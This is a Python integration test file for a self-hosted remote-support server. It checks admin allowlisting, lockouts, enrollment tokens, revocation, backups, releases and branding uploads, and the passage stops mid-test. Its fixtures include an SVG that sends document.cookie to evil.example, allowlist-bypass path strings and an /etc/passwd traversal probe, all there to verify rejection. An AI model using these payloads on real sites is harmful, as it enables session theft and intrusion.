#!/usr/bin/env python3
"""Server integration tests. Run by integration.sh (which starts the stack and probes).

Probe source addresses (172.31.250.x): 200 = the only admin-allowed address,
201 = general, 202 = login IP-lockout, 203 = enrollment lockout, 204 = concurrency,
205 = outsider for admin bypass attempts.
"""
import concurrent.futures as cf
import json
import os
import secrets
import subprocess
import sys
import time

P = os.environ["P"]
DOMAIN = os.environ["DOMAIN"]
WORK = os.environ["WORK"]
ADMIN_PW = os.environ["ADMIN_PW"]
REPO = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", ".."))
SERVER = os.path.join(WORK, "server")
RESULTS = []


# ----------------------------------------------------------------- helpers
def sh(cmd, inp=None, check=True):
    r = subprocess.run(cmd, input=inp, capture_output=True, text=True)
    if check and r.returncode != 0:
        raise RuntimeError(f"{cmd!r} failed ({r.returncode}): {r.stdout}\n{r.stderr}")
    return r


def req(ip, method, path, body=None, headers=None, url=None):
    spec = {"method": method, "url": url or f"https://{DOMAIN}{path}", "headers": headers or {}}
    if body is not None:
        spec["body"] = body
    out = json.loads(sh(["docker", "exec", "-i", f"{P}-probe-{ip}", "python3", "/t/req.py"], json.dumps(spec)).stdout)
    try:
        out["json"] = json.loads(out["body"])
    except ValueError:
        out["json"] = None
    return out


def admin(*args, check=True):
    return sh(["docker", "exec", "-e", "PANDA_OPERATOR=integration", "panda-audit",
               "python3", "/app/panda_admin.py", *args], check=check)


def in_audit(code):
    """Run Python inside panda-audit (rustdesk-api admin API as panda-svc, audit.db)."""
    pre = "import sys, json, sqlite3\nsys.path.insert(0, '/app')\nimport panda_unattended as pu\napi = pu.RustdeskApi('http://api:21114')\n"
    return sh(["docker", "exec", "-i", "panda-audit", "python3", "-"], pre + code).stdout


def dc(*args):
    return sh(["docker", "compose", "-p", P, "--project-directory", SERVER, "-f", f"{SERVER}/docker-compose.yml",
               "-f", f"{SERVER}/compose.test.yml", *args])


def check(name, cond, detail=""):
    RESULTS.append((name, bool(cond)))
    print(("  PASS  " if cond else "  FAIL  ") + name + ("" if cond else f"   -> {detail}"))


def section(t):
    print(f"\n== {t}")


def login(ip, user, pw, admin_ep=False):
    if admin_ep:
        return req(ip, "POST", "/api/admin/login", {"username": user, "password": pw, "platform": "web"})
    return req(ip, "POST", "/api/login", {"username": user, "password": pw, "id": "777000111", "uuid": "dGVzdA==",
                                          "deviceInfo": {"os": "linux", "type": "client", "name": "it"}})


def restart_caddy():
    dc("restart", "caddy")
    for _ in range(30):
        if req(201, "GET", "/")["status"] == 200:
            return
        time.sleep(1)
    raise RuntimeError("caddy did not come back")


def restart_api():
    """rustdesk-api keeps its failed-sign-in/captcha counters in memory: a restart clears them."""
    dc("restart", "api")
    for _ in range(40):
        r = sh(["docker", "exec", "panda-brand", "wget", "-qO-", "http://api:21114/api/admin/login-options"], check=False)
        if r.returncode == 0 and '"code":0' in r.stdout:
            return
        time.sleep(1)
    raise RuntimeError("api did not come back")


def enroll(ip, tok, dev, site="it-school", uuid=None, pw=None):
    return req(ip, "POST", "/api/panda/enroll", {
        "enroll_token": tok, "site": site, "id": dev, "password": pw or secrets.token_urlsafe(24),
        "hostname": f"pc-{dev}", "platform": "windows", "version": "1.0.0", "uuid": uuid or f"uuid-{dev}"})


def unlock(ip):
    admin("lock", "clear", "--ip", f"172.31.250.{ip}")


def denied(ip, *a, **kw):
    """An enrollment expected to fail; clears the address lock it may cause afterwards."""
    r = enroll(ip, *a, **kw)
    unlock(ip)
    return r


def token(site, *extra):
    out = admin("token", "create", site, *extra).stdout
    return next(w for w in out.split() if w.startswith("pe_"))


# ----------------------------------------------------------------- tests
def t_portal():
    section("portal and routing")
    r = req(201, "GET", "/")
    check("portal / is 200", r["status"] == 200 and "Panda Remote" in r["body"], r["status"])
    check("web client disabled (404)", req(201, "GET", "/webclient/")["status"] == 404)
    check("rustdesk-api reachable (/api/version)", req(201, "GET", "/api/version")["status"] == 200)


ADMIN_PATHS = ["/_admin", "/_admin/", "/_admin/index.html", "/api/admin/user/list", "/api/admin/login"]
BYPASS = ["/api//admin/user/list", "/API/admin/user/list", "/api/admin/../admin/user/list",
          "/api/%61dmin/user/list", "/_admin%2F", "/api/admin%2Fuser/list"]


def admin_closed_for(ip, label):
    bad = []
    for pth in ADMIN_PATHS:
        r = req(ip, "POST" if pth.endswith("login") else "GET", pth,
                {"username": "admin", "password": ADMIN_PW} if pth.endswith("login") else None)
        if r["status"] != 403:
            bad.append((pth, r["status"]))
    check(f"admin paths 403 for {label}", not bad, bad)


def t_admin_allowlist():
    section("admin allowlist (fail-closed)")
    admin_closed_for(200, "everyone while ADMIN_ALLOW_CIDRS is empty (172.31.250.200)")
    snip = os.path.join(SERVER, "data", "caddy-allow.d", "admin-allow.caddy")
    with open(snip, "w") as f:  # test-only: probe address is on the Docker network, which the validator rejects
        f.write("@admin_allowed remote_ip 172.31.250.200/32\nhandle @admin_allowed {\n\timport panda_admin_routes\n}\n")
    restart_caddy()
    check("allowed address gets the admin UI", req(200, "GET", "/_admin/")["status"] == 200)
    r = login(200, "admin", ADMIN_PW, admin_ep=True)
    check("allowed address can sign in to the admin API", r["status"] == 200 and (r["json"] or {}).get("code") == 0, r["body"][:120])
    admin_closed_for(205, "an address not on the list")
    leaks = []
    for pth in BYPASS:
        r = req(205, "GET", pth)
        if r["status"] == 200 or "panda-svc" in r["body"]:
            leaks.append((pth, r["status"]))
    check("path tricks do not bypass the allowlist", not leaks, leaks)
    os.remove(snip)
    restart_caddy()
    check("snippet removed -> closed again even for the allowed address", req(200, "GET", "/_admin/")["status"] == 403)
    with open(snip, "w") as f:
        f.write("@admin_allowed remote_ip 172.31.250.200/32\nhandle @admin_allowed {\n\timport panda_admin_routes\n}\n")
    restart_caddy()


def t_breakglass():
    section("break-glass listener")
    r = req(205, "GET", "", url="http://172.31.250.10:8081/_admin/")
    check("8081 serves the admin UI", r["status"] == 200, r["status"])
    r = req(205, "GET", "", url="http://172.31.250.10:8081/")
    check("8081 serves nothing else", r["status"] == 404, r["status"])
    cfg = json.loads(sh(["docker", "compose", "-f", f"{SERVER}/docker-compose.yml", "config", "--format", "json"]).stdout)
    ports = [p for p in cfg["services"]["caddy"]["ports"] if str(p.get("target")) == "8081"]
    check("8081 is published on 127.0.0.1 only", ports and all(p.get("host_ip") == "127.0.0.1" for p in ports), ports)


def t_validator():
    section("ADMIN_ALLOW_CIDRS validator")
    tmp = os.path.join(WORK, "validator")
    os.makedirs(os.path.join(tmp, "scripts"), exist_ok=True)
    sh(["cp", os.path.join(REPO, "server/scripts/admin-allow.sh"), os.path.join(tmp, "scripts/")])
    cases = [('"203.0.113.10/32 198.51.100.0/24"', 0, True), ("", 0, False), ("foo", 1, False),
             ("0.0.0.0/0", 1, False), ("10.0.0.0/8", 1, False), ("172.31.250.1", 1, False),
             ("127.0.0.1/32", 1, False), ("203.0.113.10, 203.0.113.11", 0, True),
             ('"203.0.113.10/32 bogus"', 1, False)]
    bad = []
    for val, rc_want, snip_want in cases:
        with open(os.path.join(tmp, ".env"), "w") as f:
            f.write(f"ADMIN_ALLOW_CIDRS={val}\n")
        r = sh(["bash", os.path.join(tmp, "scripts/admin-allow.sh")], check=False)
        has = os.path.exists(os.path.join(tmp, "data/caddy-allow.d/admin-allow.caddy"))
        if r.returncode != rc_want or has != snip_want:
            bad.append((val, r.returncode, has))
    check("valid -> snippet; empty/invalid/too broad/docker/loopback -> no snippet", not bad, bad)


def t_login_guard():
    section("technician sign-in lockout")
    for u, pw in (("zubair", "ZubairPw-123"), ("seth", "SethPw-123456")):
        in_audit(f"""
api._admin('/api/admin/user/create', {{'username': '{u}', 'email': '', 'nickname': '{u}', 'group_id': 1, 'is_admin': False, 'status': 1, 'remark': ''}})
uid = api.ro().execute("SELECT id FROM users WHERE username='{u}'").fetchone()[0]
api._admin('/api/admin/user/changePwd', {{'id': uid, 'password': '{pw}'}})
""")
    r = login(201, "zubair", "ZubairPw-123")
    check("good sign-in works", r["status"] == 200 and (r["json"] or {}).get("access_token"), r["body"][:100])
    codes = [login(201, "zubair", f"wrong{i}")["status"] for i in range(3)]
    check("wrong passwords are refused", codes == [400, 400, 400], codes)
    r = login(201, "zubair", "ZubairPw-123")
    check("account locked after 3 failures (even with the right password)", r["status"] == 429 and "locked" in r["body"], r)
    r = login(201, "seth", "SethPw-123456")
    check("lock is per account: another technician still signs in", r["status"] == 200, r["status"])
    time.sleep(7)
    check("lock expires", login(201, "zubair", "ZubairPw-123")["status"] == 200)
    for i in range(3):
        login(201, "zubair", f"again{i}")
    check("locked again", login(201, "zubair", "ZubairPw-123")["status"] == 429)
    out = admin("lock", "list").stdout
    check("panda-admin lock list shows it", "zubair" in out, out)
    admin("lock", "clear", "--user", "zubair")
    check("panda-admin lock clear unlocks at once", login(201, "zubair", "ZubairPw-123")["status"] == 200)
    for i in range(8):
        login(202, f"nobody{i}", "x")
    r = login(202, "seth", "SethPw-123456")
    check("address locked after 8 failures across accounts", r["status"] == 429 and "network" in r["body"], r)
    check("other addresses unaffected", login(201, "seth", "SethPw-123456")["status"] == 200)
    time.sleep(7)
    check("address lock expires", login(202, "seth", "SethPw-123456")["status"] == 200)
    for i in range(3):
        login(200, "admin", f"bad{i}", admin_ep=True)
    r = login(200, "admin", ADMIN_PW, admin_ep=True)
    check("admin sign-in locked after 3 failures", r["status"] == 429, r)
    admin("lock", "clear", "--admin-user", "admin")


def t_enrollment():
    section("enrollment tokens")
    admin("site", "add", "it-school", "--type", "school")
    admin("site", "grant", "it-school", "--user", "zubair")
    for bad in (["--days", "0"], ["--days", "91"], ["--uses", "0"], ["--uses", "5001"]):
        check(f"token create {' '.join(bad)} refused", admin("token", "create", "it-school", *bad, check=False).returncode != 0)
    t1 = token("it-school", "--uses", "1")
    check("single-use token: first device enrolls", enroll(201, t1, "1111111101")["status"] == 200)
    check("single-use token: second device refused", denied(201, t1, "1111111102")["status"] == 403)
    tx = token("it-school", "--uses", "10")
    in_audit(f"""
con = sqlite3.connect('/data/audit.db')
con.execute("UPDATE enroll_tokens SET expires_at='2000-01-01T00:00:00+00:00' WHERE token_hash=?", (pu.sha('{tx}'),))
con.commit()
""")
    check("expired token refused", denied(201, tx, "1111111103")["status"] == 403)
    tr = token("it-school", "--uses", "10")
    admin("token", "revoke", tr)
    check("revoked token refused", denied(201, tr, "1111111104")["status"] == 403)
    admin("site", "add", "other-site", "--type", "smb")
    to = token("other-site", "--uses", "10")
    check("token for another site refused", denied(201, to, "1111111105", site="it-school")["status"] == 403)
    tc = token("it-school", "--uses", "50")
    r = denied(201, tc, "1111111106", pw="short")
    check("short device password refused", r["status"] == 400, r)
    # concurrency: 7 parallel enrollments on a 5-use token -> exactly 5
    t5 = token("it-school", "--uses", "5")
    with cf.ThreadPoolExecutor(7) as ex:
        res = list(ex.map(lambda i: enroll(204, t5, f"20000000{i:02d}")["status"], range(7)))
    used = in_audit(f"print(sqlite3.connect('/data/audit.db').execute('SELECT uses FROM enroll_tokens WHERE token_hash=?', (pu.sha('{t5}'),)).fetchone()[0])").strip()
    check("concurrent enrollments never exceed max uses", res.count(200) == 5 and used == "5", (res, used))
    # takeover of an enrolled ID from another machine
    r = denied(201, tc, "1111111101", uuid="another-machine")
    check("same ID from another machine refused (409)", r["status"] == 409, r)
    r = enroll(201, tc, "1111111101")  # same uuid: reinstall on the same PC
    check("same ID from the same machine (reinstall) allowed", r["status"] == 200, r)
    admin("device", "forget", "1111111101")
    check("after device forget the ID can enroll from another machine",
          enroll(201, tc, "1111111101", uuid="another-machine")["status"] == 200)
    # enrollment lockout per address
    codes = [enroll(203, "pe_bogus" + str(i), f"30000000{i}")["status"] for i in range(3)]
    r = enroll(203, tc, "3000000099")
    check("address locked after 3 failed enrollments (even with a valid token)", codes == [403] * 3 and r["status"] == 429, (codes, r))
    check("other addresses unaffected", enroll(201, tc, "3000000098")["status"] == 200)
    time.sleep(7)
    check("enrollment lock expires", enroll(203, tc, "3000000099")["status"] == 200)


def t_revocation():
    section("revocation takes effect on the next attempt")
    tok = token("it-school", "--uses", "20")
    devs = {}
    for d in ("4000000001", "4000000002", "4000000003"):
        r = enroll(201, tok, d)
        devs[d] = r["json"]["device_token"]
    bearer = login(201, "zubair", "ZubairPw-123")["json"]["access_token"]

    def intent(dev, b=bearer):
        return req(201, "POST", "/api/panda/intent", {"device_id": dev, "tech_rustdesk_id": "777000111"},
                   headers={"Authorization": f"Bearer {b}"})

    def authorize(dev, version=""):
        return req(201, "POST", "/api/panda/authorize", {"device_id": dev, "device_token": devs[dev],
                                                         "peer_id": "777000111", "peer_name": "Zubair", "version": version})["json"]

    d1 = "4000000001"
    check("intent accepted for a granted technician", intent(d1)["status"] == 200)
    a = authorize(d1, version="1.0.1")
    check("authorize allows with a fresh intent", a.get("allow") is True and a.get("technician") == "zubair", a)
    ver = in_audit(f"print(sqlite3.connect('/data/audit.db').execute(\"SELECT version FROM devices WHERE device_id='{d1}'\").fetchone()[0])").strip()
    check("device version updated from authorize (update rollout visible)", ver == "1.0.1", ver)
    check("intent is single-use", authorize(d1).get("allow") is False)
    intent(d1)
    admin("device", "revoke", d1)
    a = authorize(d1)
    check("device revoke: very next authorize refused", a.get("allow") is False and "revoked" in a.get("reason", ""), a)
    check("revoked device cannot re-enroll with a valid token", denied(201, tok, d1)["status"] == 403)
    admin("device", "unrevoke", d1)
    check("after unrevoke it can re-enroll", enroll(201, tok, d1)["status"] == 200)
    d2 = "4000000002"
    intent(d2)
    admin("tech", "revoke", "zubair")
    a = authorize(d2)
    check("technician revoke: pending intent refused at once", a.get("allow") is False, a)
    check("technician revoke: old sign-in token refused", intent(d2)["status"] == 401)
    check("technician revoke: cannot sign in", login(201, "zubair", "ZubairPw-123")["status"] != 200)
    admin("tech", "enable", "zubair")
    admin("lock", "clear", "--user", "zubair")
    bearer2 = login(201, "zubair", "ZubairPw-123")["json"]["access_token"]
    intent(d2, bearer2)
    check("re-enabled technician works again", authorize(d2).get("allow") is True)
    d3 = "4000000003"
    r = req(201, "POST", "/api/panda/unenroll", {"device_id": d3, "device_token": devs[d3]})
    check("uninstall unenrolls the device", r["status"] == 200, r)
    check("uninstall is not sticky: reinstall with a valid token enrolls", enroll(201, tok, d3)["status"] == 200)
    r = req(201, "GET", "/api/panda/rmm/devices", headers={"Authorization": "Bearer wrong"})
    check("RMM hook refuses a wrong token", r["status"] == 401, r["status"])
    r = req(201, "GET", "/api/panda/rmm/devices", headers={"Authorization": "Bearer rmm-test-token-0123456789"})
    check("RMM hook lists devices, never passwords", r["status"] == 200 and "password" not in r["body"], r["status"])


def t_audit_chain():
    section("audit chain")
    r = sh(["docker", "run", "--rm", "-v", f"{SERVER}:/w", "alpine:3.20", "sh", "-c",
            "apk add -q bash python3 sqlite >/dev/null && cd /w && bash scripts/audit-verify.sh"], check=False)
    check("hash chain verifies", r.returncode == 0 and "OK" in r.stdout, r.stdout[-300:] + r.stderr[-300:])
    ev = sh(["docker", "run", "--rm", "-v", f"{SERVER}/data/audit:/a:ro", "alpine:3.20", "sh", "-c", "cat /a/events-*.jsonl"]).stdout
    for needle in ('"action":"login-failed"', '"action":"lockout"', '"action":"login"', '"enroll-denied-conflict"',
                   '"action":"device-revoke"', '"action":"tech-revoke"', '"action":"lock-clear"'):
        check(f"audit log records {needle}", needle in ev)


def t_backup_restore():
    section("encrypted backup / restore")
    script = r"""
set -e
apk add -q bash age sqlite coreutils tar findutils git >/dev/null
cd /w
age-keygen -o /tmp/key 2>/dev/null
export BACKUP_AGE_RECIPIENTS="$(age-keygen -y /tmp/key)" BACKUP_DIR=/tmp/bk
bash scripts/backup.sh
f=$(ls /tmp/bk/*.tar.age)
if tar -tf "$f" >/dev/null 2>&1; then echo "PLAINTEXT"; fi
if grep -a -q "PRIVATE" "$f" || grep -a -q "$(head -c 20 data/keys/id_ed25519)" "$f"; then echo "KEYLEAK"; fi
bash scripts/restore.sh --verify "$f" /tmp/key && echo VERIFY_OK
age -d -i /tmp/key "$f" | tar -tf - | grep -q 'branding.tar$' && echo BRANDING_IN_BACKUP
age -d -i /tmp/key "$f" | tar -xOf - ./branding.tar | tar -tf - | grep -q '^branding/current' && echo BRANDING_LIVE_SET
age-keygen -o /tmp/other 2>/dev/null
bash scripts/restore.sh --verify "$f" /tmp/other >/dev/null 2>&1 || echo WRONGKEY_REFUSED
cp "$f" /tmp/t.age; printf 'X' | dd of=/tmp/t.age bs=1 seek=300 conv=notrunc 2>/dev/null
bash scripts/restore.sh --verify /tmp/t.age /tmp/key >/dev/null 2>&1 || echo TAMPER_REFUSED
unset BACKUP_AGE_RECIPIENTS; sed -i '/^BACKUP_AGE_RECIPIENTS/d' .env
bash scripts/backup.sh >/dev/null 2>&1 || echo NO_RECIPIENT_REFUSED
"""
    r = sh(["docker", "run", "--rm", "-v", f"{SERVER}:/w", "alpine:3.20", "sh", "-c", script], check=False)
    o = r.stdout + r.stderr
    check("backup is encrypted (not a readable tar, no key material)", "PLAINTEXT" not in o and "KEYLEAK" not in o and r.returncode == 0, o[-400:])
    check("restore --verify decrypts and checks every file", "VERIFY_OK" in o, o[-400:])
    check("backup contains the portal branding (live set + history)", "BRANDING_IN_BACKUP" in o and "BRANDING_LIVE_SET" in o, o[-400:])
    check("wrong identity file refused", "WRONGKEY_REFUSED" in o)
    check("tampered backup refused", "TAMPER_REFUSED" in o)
    check("no recipient configured -> backup refuses to write plaintext", "NO_RECIPIENT_REFUSED" in o)


def t_portal_release():
    section("portal releases: stage, check, promote, rollback, prune")
    script = r"""
set -e
apk add -q bash python3 coreutils findutils >/dev/null
adduser -D pandadeploy 2>/dev/null || true
S=/r/portal/scripts; D=/tmp/dl; mkdir -p $D/releases
i=0
for v in 1.0.0 1.0.1 1.0.2; do
  i=$((i+1)); A=/tmp/art-$v; mkdir -p $A
  for n in PandaRemoteSupport PandaRemoteTechnician; do echo "$n $v" > $A/$n.exe; cp $A/$n.exe $A/$n-$v-windows-x64.exe; done
  echo "msi $v" > $A/PandaRemoteService.msi; cp $A/PandaRemoteService.msi $A/PandaRemoteService-$v-windows-x64.msi
  for e in support technician; do echo "$e $v" > $A/panda-remote-$e-linux-x86_64.tar.gz; cp $A/panda-remote-$e-linux-x86_64.tar.gz $A/panda-remote-$e-$v-linux-x86_64.tar.gz; done
  python3 $S/stage-release.py $A $v /tmp/stage-$v >/dev/null
  cp -a /tmp/stage-$v/releases/$v $D/releases/
  touch -d "2027-01-0$i" $D/releases/$v/manifest.json
  python3 $S/check-release.py /tmp/stage-$v/releases/$v/current --portal /r/portal/index.html --require PandaRemoteSupport.exe PandaRemoteService.msi >/dev/null && echo "CHECK_OK_$v"
done
export DOWNLOADS_DIR=$D
P=/r/server/scripts/portal-release.sh
bash $P promote 1.0.2 >/dev/null && grep -q "PandaRemoteSupport 1.0.2" $D/PandaRemoteSupport.exe && echo LIVE_102
python3 $S/check-release.py $D --portal /r/portal/index.html >/dev/null && echo TREE_OK
bash $P rollback >/dev/null && grep -q "1.0.1" $D/PandaRemoteSupport.exe && grep -q '"version": "1.0.1"' $D/manifest.json && echo ROLLBACK_101
bash $P rollback 1.0.0 >/dev/null && grep -q "1.0.0" $D/PandaRemoteService.msi && echo ROLLBACK_100
[ "$(stat -c %U $D/PandaRemoteSupport.exe)" = pandadeploy ] && echo OWNER_OK
bash $P promote 1.0.2 >/dev/null
echo tampered > $D/releases/1.0.1/current/PandaRemoteSupport.exe
bash $P promote 1.0.1 >/dev/null 2>&1 || { grep -q "1.0.2" $D/PandaRemoteSupport.exe && echo TAMPER_BLOCKED; }
bash $P prune --keep 2 >/dev/null
[ ! -d $D/releases/1.0.0 ] && [ -d $D/releases/1.0.1 ] && [ -d $D/releases/1.0.2 ] && echo PRUNED
bash $P promote 1.0.1 >/dev/null 2>&1 || true
bash $P prune --keep 1 >/dev/null 2>&1 || echo KEEP_MIN
"""
    r = sh(["docker", "run", "--rm", "-v", f"{REPO}:/r:ro", "alpine:3.20", "sh", "-c", script], check=False)
    o = r.stdout + r.stderr
    for v in ("1.0.0", "1.0.1", "1.0.2"):
        check(f"staged release {v} passes check-release (checksums, manifest, portal links)", f"CHECK_OK_{v}" in o, o[-500:])
    check("promote makes a release live", "LIVE_102" in o, o[-500:])
    check("live tree + kept releases verify", "TREE_OK" in o, o[-500:])
    check("rollback (no argument) goes to the previous release", "ROLLBACK_101" in o, o[-500:])
    check("rollback to a named release", "ROLLBACK_100" in o, o[-500:])
    check("files stay owned by the deploy user (CI can overwrite them)", "OWNER_OK" in o, o[-500:])
    check("a release with a bad checksum is never made live", "TAMPER_BLOCKED" in o, o[-500:])
    check("prune keeps the newest N and never the live one", "PRUNED" in o, o[-500:])
    check("prune refuses to keep fewer than 2", "KEEP_MIN" in o, o[-500:])


def t_smoke_connect():
    section("connection smoke test (ops/smoke_connect.py, used by deploy.sh and the watcher)")
    base = ["docker", "run", "--rm", "--network", os.environ.get("NET", f"{P}_panda"),
            "-v", f"{REPO}/server/ops:/o:ro", "-v", f"{SERVER}/data/keys/id_ed25519.pub:/k.pub:ro", "python:3.12-alpine",
            "python3", "/o/smoke_connect.py", "--host", "hbbs", "--relay-host", "hbbr", "--state", "/tmp/s.json"]
    r = sh(base + ["--key-file", "/k.pub"], check=False)
    check("smoke_connect passes against the stack", r.returncode == 0 and "7/7 passed" in r.stdout, r.stdout[-600:] + r.stderr[-300:])
    wrong = base[:base.index("python3")] + ["sh", "-c", "echo AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA= > /tmp/w.pub && python3 /o/smoke_connect.py "
                                            "--host hbbs --relay-host hbbr --state /tmp/s.json --key-file /tmp/w.pub"]
    r = sh(wrong, check=False)
    check("smoke_connect fails with the wrong server key", r.returncode != 0, r.stdout[-300:])


def t_technicians():
    section("technician accounts (panda-admin group add / tech add)")
    r = admin("group", "add", "techs-it", check=False)
    check("group add creates the group", r.returncode == 0 and "created" in r.stdout, r.stdout + r.stderr)
    check("group add is idempotent", "already exists" in admin("group", "add", "techs-it").stdout)
    pw = "It-" + secrets.token_urlsafe(12)
    r = sh(["docker", "exec", "-i", "-e", "PANDA_OPERATOR=integration", "panda-audit", "python3", "/app/panda_admin.py",
            "tech", "add", "it-tech", "--group", "techs-it"], pw, check=False)
    check("tech add creates the user", r.returncode == 0, r.stdout + r.stderr)
    check("tech add never prints the password", pw not in r.stdout + r.stderr)
    r = sh(["docker", "exec", "-i", "panda-audit", "python3", "/app/panda_admin.py", "tech", "add", "it-tech2",
            "--group", "techs-it"], "short", check=False)
    check("tech add refuses a short password", r.returncode != 0)
    out = login(205, "it-tech", pw)
    check("new technician can sign in", out["status"] == 200 and bool((out["json"] or {}).get("access_token")), str(out)[:300])
    check("tech add is in the audit log", in_audit("print(open(sorted(__import__('glob').glob('/data/events-*.jsonl'))[-1]).read().count('tech-add'))").strip() != "0")


def mkpng(w, h, rgba):
    """Minimal RGBA PNG without Pillow (host Python may not have it)."""
    import struct
    import zlib

    def chunk(t, d):
        return struct.pack(">I", len(d)) + t + d + struct.pack(">I", zlib.crc32(t + d) & 0xffffffff)
    row = b"\0" + bytes(rgba) * w
    return (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 6, 0, 0, 0))
            + chunk(b"IDAT", zlib.compress(row * h)) + chunk(b"IEND", b""))


EVIL_SVG = b"""<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 300 100" onload="alert(1)">
<script>fetch('https://evil.example/?c='+document.cookie)</script>
<foreignObject width="10" height="10"><iframe xmlns="http://www.w3.org/1999/xhtml" src="https://evil.example"/></foreignObject>
<image href="https://evil.example/track.png" width="10" height="10"/>
<rect width="300" height="100" fill="#DD3333" onclick="steal()"/><circle cx="50" cy="50" r="30" fill="url(https://evil.example/x)"/>
</svg>"""


def live_v():
    with open(os.path.join(SERVER, "data", "branding", "current", "v")) as f:
        return f.read().strip()


def brand_login(ip, user, pw):
    import urllib.parse
    r = req_raw(ip, "POST", "/_admin/brand/login", body=urllib.parse.urlencode({"username": user, "password": pw}),
                headers={"Content-Type": "application/x-www-form-urlencoded", "Origin": f"https://{DOMAIN}"},
                noredirect=True)
    cookie = (r["headers"].get("set-cookie") or "").split(";")[0]
    if r["status"] != 303 or not cookie.startswith("panda_brand="):
        return None, None, r
    page = req_raw(ip, "GET", "/_admin/brand/", headers={"Cookie": cookie})
    import re
    m = re.search(r'data-csrf="([^"]+)"', page["body"])
    return cookie, (m.group(1) if m else None), page


def req_raw(ip, method, path, body=None, headers=None, body_b64=None, noredirect=False):
    spec = {"method": method, "url": f"https://{DOMAIN}{path}", "headers": headers or {}, "noredirect": noredirect}
    if body is not None:
        spec["body"] = body
    if body_b64 is not None:
        spec["body_b64"] = body_b64
    out = json.loads(sh(["docker", "exec", "-i", f"{P}-probe-{ip}", "python3", "/t/req.py"], json.dumps(spec)).stdout)
    try:
        out["json"] = json.loads(out["body"])
    except ValueError:
        out["json"] = None
    return out


def upload(ip, cookie, csrf, kind, data, origin=None):
    import base64
    h = {"Cookie": cookie, "Content-Type": "application/octet-stream", "X-Filename": "test-file"}
    if csrf:
        h["X-CSRF"] = csrf
    if origin:
        h["Origin"] = origin
    return req_raw(ip, "POST", f"/_admin/brand/api/stage?kind={kind}", headers=h, body_b64=base64.b64encode(data).decode())


def brand_post(ip, cookie, csrf, path):
    return req_raw(ip, "POST", f"/_admin/brand/api/{path}", body="", headers={"Cookie": cookie, "X-CSRF": csrf})


def brand_cli(*args, data=None):
    return subprocess.run(["docker", "exec", "-i", "-e", "PANDA_OPERATOR=integration", "panda-brand",
                           "python3", "/app/brand.py", *args], input=data, capture_output=True)


def t_branding():
    section("portal branding (panda-brand)")
    for _ in range(30):
        if os.path.exists(os.path.join(SERVER, "data", "branding", "current", "v")):
            break
        time.sleep(2)
    v0 = live_v()
    page = req(201, "GET", "/")
    check("portal page rendered by templates (no raw {{ }})", page["status"] == 200 and "{{" not in page["body"], page["body"][:200])
    check("portal references the live set with ?v=<version>",
          f"/brand/favicon.ico?v={v0}" in page["body"] and f"/brand/logo.png?v={v0}" in page["body"]
          and f"/brand/og-image.png?v={v0}" in page["body"] and f"/brand/site.webmanifest?v={v0}" in page["body"], v0)
    check("Open Graph image uses the public domain", f'content="https://{DOMAIN}/brand/og-image.png?v={v0}"' in page["body"])
    r = req_raw(201, "GET", f"/brand/favicon.ico?v={v0}")
    check("versioned asset: 200 + cached immutably", r["status"] == 200 and "immutable" in r["headers"].get("cache-control", ""),
          (r["status"], r["headers"].get("cache-control")))
    r = req_raw(201, "GET", "/brand/favicon-32.png")
    check("unversioned asset: revalidated (no-cache)", r["status"] == 200 and r["headers"].get("cache-control") == "no-cache",
          r["headers"].get("cache-control"))
    check("portal page itself is not cached", req_raw(201, "GET", "/")["headers"].get("cache-control") == "no-cache")
    for f in ("state.json", "src-logo.png", "v", "build.json", "../../../etc/passwd"):
        r = req_raw(201, "GET", f"/brand/{f}")
        check(f"/brand/{f} not served", r["status"] in (404, 400) or (f.startswith("..") and "root:" not in r["body"]), r["status"])
    m = req_raw(201, "GET", f"/brand/site.webmanifest?v={v0}")
    check("web manifest lists 192/512 icons with the version", m["json"] and all(i["src"].endswith(v0) for i in m["json"]["icons"]))

    section("branding admin page: allowlist, sign-in, CSRF")
    snip = os.path.join(SERVER, "data", "caddy-allow.d", "admin-allow.caddy")
    if not os.path.exists(snip):            # running alone (ONLY=t_branding): open admin for probe .200
        with open(snip, "w") as f:
            f.write("@admin_allowed remote_ip 172.31.250.200/32\nhandle @admin_allowed {\n\timport panda_admin_routes\n}\n")
        restart_caddy()
    check("admin page 403 outside ADMIN_ALLOW_CIDRS", req_raw(205, "GET", "/_admin/brand/")["status"] == 403)
    r = req_raw(200, "GET", "/_admin/brand/")
    check("admin page shows sign-in on the allowed address", r["status"] == 200 and 'name="password"' in r["body"])
    check("API refuses without a session", upload(200, "panda_brand=nope", "x", "logo", mkpng(64, 64, (0, 0, 0, 255)))["status"] == 403)
    # Earlier sections leave failed sign-ins from .200 in rustdesk-api's captcha counter: start clean.
    restart_api()
    # (not "admin": t_login_guard leaves admin failures in the guard's window; a 4th would lock it)
    cookie, _, r = brand_login(200, "brand-nobody", "wrong-password-123")
    check("wrong password refused", cookie is None and "Wrong username or password" in r["body"], r["body"][-300:])
    for i in (2, 3):
        brand_login(200, f"brand-nobody{i}", "wrong-password-123")
    r = req_raw(200, "GET", "/_admin/brand/")
    check("after repeated failures the sign-in page shows rustdesk-api's captcha",
          'name="captcha_id"' in r["body"] and 'src="data:image/png;base64,' in r["body"], r["body"][-400:])
    cookie, _, r = brand_login(200, "brand-nobody4", "wrong-password-123")
    check("sign-in without the captcha asks for it (not 'wrong password')",
          cookie is None and "characters shown in the picture" in r["body"], r["body"][-300:])
    restart_api()
    cookie, csrf, page = brand_login(200, "admin", ADMIN_PW)
    import re as _re
    err = _re.search(r'class="err">([^<]*)', page.get("body", ""))
    check("admin signs in (HttpOnly, Secure, SameSite=Strict cookie)", bool(cookie and csrf),
          err.group(1) if err else page.get("body", "")[:200])
    r = upload(200, cookie, None, "logo", mkpng(200, 80, (0, 0, 0, 255)))
    check("upload without CSRF token refused", r["status"] == 403, r["status"])
    r = upload(200, cookie, csrf, "logo", mkpng(200, 80, (0, 0, 0, 255)), origin="https://evil.example")
    check("cross-site Origin refused", r["status"] == 403, r["status"])

    section("branding upload validation")
    r = upload(200, cookie, csrf, "logo", b"\xff\xd8\xff\xe0\x00\x10JFIF\x00" + b"\0" * 100)
    check("JPEG refused with a clear message", r["status"] == 400 and "Only PNG, SVG or ICO" in r["body"], r["body"])
    r = upload(200, cookie, csrf, "logo", b"MZ\x90\x00" + b"\0" * 200)
